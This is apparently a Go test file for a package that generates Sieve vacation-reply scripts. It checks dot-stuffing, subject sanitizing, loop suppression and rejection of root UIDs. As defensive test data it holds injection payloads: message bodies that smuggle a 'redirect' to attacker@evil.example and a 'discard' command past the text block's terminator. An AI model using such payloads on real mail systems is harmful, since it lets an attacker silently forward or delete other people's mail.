package sieve

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestDotStuffingNeutralizesSieveInjection(t *testing.T) {
	payload := "Out of office\n.\n;\nredirect \"attacker@evil.example\";\n."
	script := BuildVacationScript("OOO \"Urgent\"\r\nNext", payload, 3)

	if strings.Contains(script, "\n.\n;\nredirect") {
		t.Fatalf("unescaped dot terminator allowed Sieve injection:\n%s", script)
	}
	if !strings.Contains(script, "\n..\n;\nredirect") {
		t.Fatalf("expected RFC 5228 dot-stuffed lines in script:\n%s", script)
	}
	if !strings.Contains(script, `:subject "OOO \"Urgent\" Next"`) {
		t.Fatalf("expected sanitized subject header in script:\n%s", script)
	}
	if !strings.Contains(script, `not exists "List-Unsubscribe"`) {
		t.Fatalf("expected vacation loop suppression headers:\n%s", script)
	}
}

func TestWriteSieveRejectsRootUIDAndWritesAtomically(t *testing.T) {
	ctx := context.Background()
	tmpDir := t.TempDir()

	if _, err := WriteAndCompileMailboxSieve(ctx, SieveWriteInput{
		VmailBaseDir: tmpDir, DomainName: "example.com", LocalPart: "alice",
		ScriptName: "vacation", ScriptContent: "require [\"vacation\"];", UID: 0, GID: 0,
	}); err == nil {
		t.Fatal("expected UID 0 to be rejected")
	}

	script := BuildVacationScript("Away", "Back Monday\n.\ndiscard;", 1)
	outPath, err := WriteAndCompileMailboxSieve(ctx, SieveWriteInput{
		VmailBaseDir: tmpDir, DomainName: "example.com", LocalPart: "alice",
		ScriptName: "vacation", ScriptContent: script, UID: DefaultVmailUID, GID: DefaultVmailGID,
	})
	if err != nil {
		t.Fatalf("unexpected error writing sieve script: %v", err)
	}
	raw, err := os.ReadFile(filepath.Clean(outPath))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(raw), "\n..\ndiscard;") {
		t.Fatalf("expected dot-stuffed body on disk, got:\n%s", string(raw))
	}
}
